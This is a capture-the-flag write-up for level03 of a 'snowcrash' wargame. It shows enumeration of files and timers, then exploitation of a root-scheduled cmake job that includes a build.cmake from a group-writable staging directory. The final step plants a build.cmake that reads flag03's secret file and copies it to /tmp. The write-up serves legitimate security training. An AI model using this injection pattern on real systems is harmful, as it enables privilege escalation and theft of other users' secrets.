# LEVEL03

## 1. Investigation of the user 'level03' and the file 'flag03'

```bash
level03@snowcrash:~$ id
uid=1004(level03) gid=1006(level03) groups=1006(level03),988(burbclave),1001(levelgroup)
level03@snowcrash:~$ stat -c '%U %G' /home/flag03
flag03 flag03
```

## 2. Find all the files owned by the user 'flag03' and the group 'burbclave'

```bash
level03@snowcrash:~$ find / -user flag03 2>/dev/null
/home/flag03
/etc/burbclave
/opt/snowcrash/level03/CMakeLists.txt
level03@snowcrash:~$ find / -group burbclave 2>/dev/null
/var/lib/burbclave
/var/lib/burbclave/staging
```

## 3. Check the permissions for suspecious files

```bash
level03@snowcrash:~$ l -al /opt/snowcrash/level03/
total 12
drwxr-xr-x  2 root   root    4096 Jun  9  2026 ./
drwxr-xr-x 18 root   root    4096 Jun  9  2026 ../
-rw-r-----  1 flag03 level03 2327 Jun  9  2026 CMakeLists.txt
level03@snowcrash:~$ l -al /var/lib/burbclave/staging/
total 8
drwxrwxr-x 2 root burbclave 4096 Jun  9  2026 ./
drwxrwxr-x 3 root burbclave 4096 Jun  9  2026 ../
```

**Explanation:**
- `CMakeLists.txt`	: A text file containing the settings and instructions for the build tool CMake to build a project.

## 4. Check processes

```bash
level03@snowcrash:~$ ps -f -u flag03
UID          PID    PPID  C STIME TTY          TIME CMD
level03@snowcrash:~$ ps -f -g burbclave
UID          PID    PPID  C STIME TTY          TIME CMD
level03@snowcrash:~$ systemctl list-timers --all --no-pager
NEXT                            LEFT LAST                           PASSED UNIT                           ACTIVATES                       
Tue 2026-12-29 13:55:49 UTC       5s Tue 2026-12-29 13:55:19 UTC   24s ago metaverse.timer                metaverse.service
Tue 2026-12-29 13:56:02 UTC      18s Tue 2026-12-29 13:55:02 UTC   41s ago burbclave.timer                burbclave.service
...
level03@snowcrash:~$ systemctl status burbclave.service 
× burbclave.service - Burbclave build runner (one-shot)
     Loaded: loaded (/etc/systemd/system/burbclave.service; static)
     Active: failed (Result: exit-code) since Tue 2026-12-29 14:08:23 UTC; 49s ago
TriggeredBy: ● burbclave.timer
    Process: 4793 ExecStart=/usr/bin/cmake -P /opt/snowcrash/level03/CMakeLists.txt (code=exited, status=1/FAILURE)
   Main PID: 4793 (code=exited, status=1/FAILURE)
        CPU: 6ms
```

**Explanation:**
- `-f`				: Do full-format listing.
- `list-timers`		: List timer units currently in memory, ordered by the time they elapse next.
- `--no-pager`		: Do not pipe output into a pager.
- `cmake -P`		: Run the file as a script from start to finish.


## 5. Inspect CMakeLists.txt

```bash
level03@snowcrash:~$ cat /opt/snowcrash/level03/CMakeLists.txt 
cmake_minimum_required(VERSION 3.20)

...

file(READ "/etc/burbclave/burbclave.conf" CONF_CONTENT)

string(REGEX MATCH "runtime_base=([^\n]+)" _ ${CONF_CONTENT})
set(RUNTIME_BASE ${CMAKE_MATCH_1})

string(REGEX MATCH "workspace=([^\n]+)" _ ${CONF_CONTENT})
set(WORKSPACE_NAME ${CMAKE_MATCH_1})

string(CONCAT RESOLVED_BUILD_PATH "${RUNTIME_BASE}" "/" "${WORKSPACE_NAME}")

include(${RESOLVED_BUILD_PATH}/build.cmake)
```

**Explanation:**
- The contents of .cmake file are executed as-is.

## 6. Create the build.cmake file.

```bash
level03@snowcrash:~$ cat > /var/lib/burbclave/staging/build.cmake << 'EOF'
file(READ "/home/flag03/.flag" FLAG03)
file(WRITE "/tmp/level03_flag" "${FLAG03}")
EOF
level03@snowcrash:~$ systemctl status burbclave.service 
○ burbclave.service - Burbclave build runner (one-shot)
     Loaded: loaded (/etc/systemd/system/burbclave.service; static)
     Active: inactive (dead) since Tue 2026-12-29 14:43:25 UTC; 3s ago
TriggeredBy: ● burbclave.timer
    Process: 7152 ExecStart=/usr/bin/cmake -P /opt/snowcrash/level03/CMakeLists.txt (code=exited, status=0/SUCCESS)
   Main PID: 7152 (code=exited, status=0/SUCCESS)
        CPU: 4ms
```
